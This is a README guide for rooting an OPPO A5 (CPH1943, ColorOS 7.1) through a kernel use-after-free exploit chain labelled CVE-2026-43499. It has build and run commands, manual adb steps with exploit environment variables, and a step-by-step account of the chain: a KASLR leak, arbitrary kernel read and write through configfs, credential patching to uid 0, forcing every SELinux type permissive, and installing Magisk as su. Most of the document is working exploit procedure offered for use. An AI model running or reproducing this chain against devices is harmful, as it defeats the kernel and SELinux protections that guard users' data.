# Root guide — OPPO A5 (CPH1943 / C.98)

Target: CPH1943, Android 10, ColorOS 7.1, build CPH1943EX_11_C.98, kernel 4.14.117-perf+.

Verified on a real device (2026-12-27): after a reboot, one run of `scripts/40-root-magisk.sh`
gets root back. Result: `magisk64 -v` → `31.1:MAGISK:R`, `su -c id` → uid=0.

## What you get

- uid 0 through GhostLock (CVE-2026-43499) + configfs arbitrary read/write
- SELinux permissive for all types (fake `policydb.permissive_map`)
- Magisk v31.1 as the su provider (daemon started from the init domain)

## Requirements

| Item | Example |
|---|---|
| Android NDK | r27c (r29 works) |
| Magisk APK | v31.1 (`Magisk-v31.1.apk`) |
| adb | platform-tools |
| Device | USB debugging on, adb attached |

One punch per boot. If the run fails, reboot the device and start over.

## Build

```bash
cd oppo-a5-root/exploit
make NDK=/path/to/android-ndk-r27c
# -> build/embed/su_daemon_aarch64_pie, preload.so
```

## Run (script)

```bash
export ANDROID_SERIAL=<serial>    # only needed when several devices are attached
./scripts/40-root-magisk.sh /path/to/Magisk-v31.1.apk ./exploit/preload.so
```

The script:

1. pushes `preload.so` to `/data/local/tmp/preload_cph1943.so`
2. extracts the arm64 binaries from the Magisk APK to `/data/local/tmp/pkg/`
   (`magisk`, `magiskpolicy`, `magiskinit`, `magiskboot`, `busybox`)
3. runs the exploit with `KCFI_G29=1` and `KCFI_SID_PID=<adbd pid>`
4. waits for `cfi wr: DONE` and prints `magisk64 -v` / `su -c id`

## Run (manual)

```bash
SER=<serial>
adb -s $SER push exploit/preload.so /data/local/tmp/preload_cph1943.so

# Magisk binaries
mkdir -p /tmp/mkpkg && cd /tmp/mkpkg
unzip -o -q -j Magisk-v31.1.apk \
  lib/arm64-v8a/libmagisk.so lib/arm64-v8a/libmagiskpolicy.so \
  lib/arm64-v8a/libmagiskinit.so lib/arm64-v8a/libmagiskboot.so \
  lib/arm64-v8a/libbusybox.so
mv libmagisk.so magisk; mv libmagiskpolicy.so magiskpolicy
mv libmagiskinit.so magiskinit; mv libmagiskboot.so magiskboot; mv libbusybox.so busybox
adb -s $SER shell mkdir -p /data/local/tmp/pkg
for f in magisk magiskpolicy magiskinit magiskboot busybox; do
  adb -s $SER push $f /data/local/tmp/pkg/$f
done

# exploit (about 12 s to DONE)
PID=$(adb -s $SER shell pidof adbd | tr -d '\r')
adb -s $SER shell "cd /data/local/tmp && env LD_PRELOAD=./preload_cph1943.so \
  KCFI_UNLOCK_CHAIN=early KCFI_MAX_ATTEMPTS=1 KCFI_FOPS_RW=file KCFI_WRITE_ROOT=1 \
  KCFI_HOLD=1 KCFI_G29=1 KCFI_SID_PID=$PID id > g.log 2>&1"

adb -s $SER shell 'grep -a "cfi wr: DONE" /data/local/tmp/g.log'
```

On success `/sbin` is a bind mount of `/data/local/tmp/sbsu`, providing `/sbin/magisk64`,
`/sbin/su` (symlink) and `/sbin/.magisk/device/socket`.

## Verify

```bash
SER=<serial>
adb -s $SER shell 'magisk64 -v'
adb -s $SER shell 'su -c id'
adb -s $SER shell 'su -c "echo ok > /data/local/tmp/su_ok.txt; ls -l /data/local/tmp/su_ok.txt"'
adb -s $SER shell 'su -c "ls /data/adb/magisk"'
```

## What the exploit does

1. KGSL leak → kernel base (KASLR)
2. GhostLock (futex PI UAF, CVE-2026-43499): pselect fd_set → configfs fake fops → arbitrary
   kernel read
3. `KCFI_WRITE_ROOT=1`: swap the `struct file` dentry for a fake configfs dentry, then
   `attr->store = memcpy` gives arbitrary kernel write → patch creds → uid/gid 0
4. fake `policydb.permissive_map` ebitmap (8 nodes at 0xb00, covers types 0..3071) → all
   types permissive
5. switch the thread SID to init, setns into `/proc/<adbd>/ns/mnt`, bind-mount
   `/data/local/tmp/sbsu` on `/sbin`, start `/sbin/magisk64 --daemon` in the init domain
6. `magisk64 --sqlite "INSERT OR REPLACE INTO policies (uid,policy,until,logging,notification) VALUES (2000,2,0,1,0);"`
   → allow uid 2000 (adb shell) to use su
7. `/sbin/su` → symlink to magisk64 (magiskd's is_client compares /proc/<pid>/exe inodes)

More details: [technical-notes.md](technical-notes.md).

## Limitations

- Everything (permissive map, magiskd, /sbin bind mount) is lost on reboot; run the script
  again or use the watchdog ([persistence.md](persistence.md)).
- One punch per boot.
- The su child shell runs as `u:r:oppo_shell:s0` (allowed only because of permissive).
  Magisk sepolicy and Zygisk are not configured.
- Other builds (C.97, CPH1931, ...) need new offsets in
  `exploit/targets/oppo-cph1931/target.h`.

## Troubleshooting

| Symptom | Cause / fix |
|---|---|
| `su: inaccessible or not found` | exploit did not finish or device rebooted → run again |
| `Cannot connect to daemon` | magiskd is not running (the G29 step failed) |
| `Permission denied` from su | is_client inode mismatch (su not a symlink) or uid 2000 row missing |
| su prints nothing | not all types permissive (needs the full permissive_map, not per-type) |
| Reboot 1-2 min after root | ebitmap nodes overlapped the 0xd00..0xf80 working area (use 0xb00), or the ashmem fops were left hijacked |

## Credits

- GhostLock (CVE-2026-43499) research: [GhostLock-OPPO-PCKM00](https://github.com/yijiacloud/GhostLock-OPPO-PCKM00) (Apache-2.0)
- Magisk: [topjohnwu/Magisk](https://github.com/topjohnwu/Magisk) (GPL-3.0)
- Reference: [WJNKAC/CVE-2026-43499-OPPO-A5-PBBT30](https://github.com/WJNKAC/CVE-2026-43499-OPPO-A5-PBBT30)
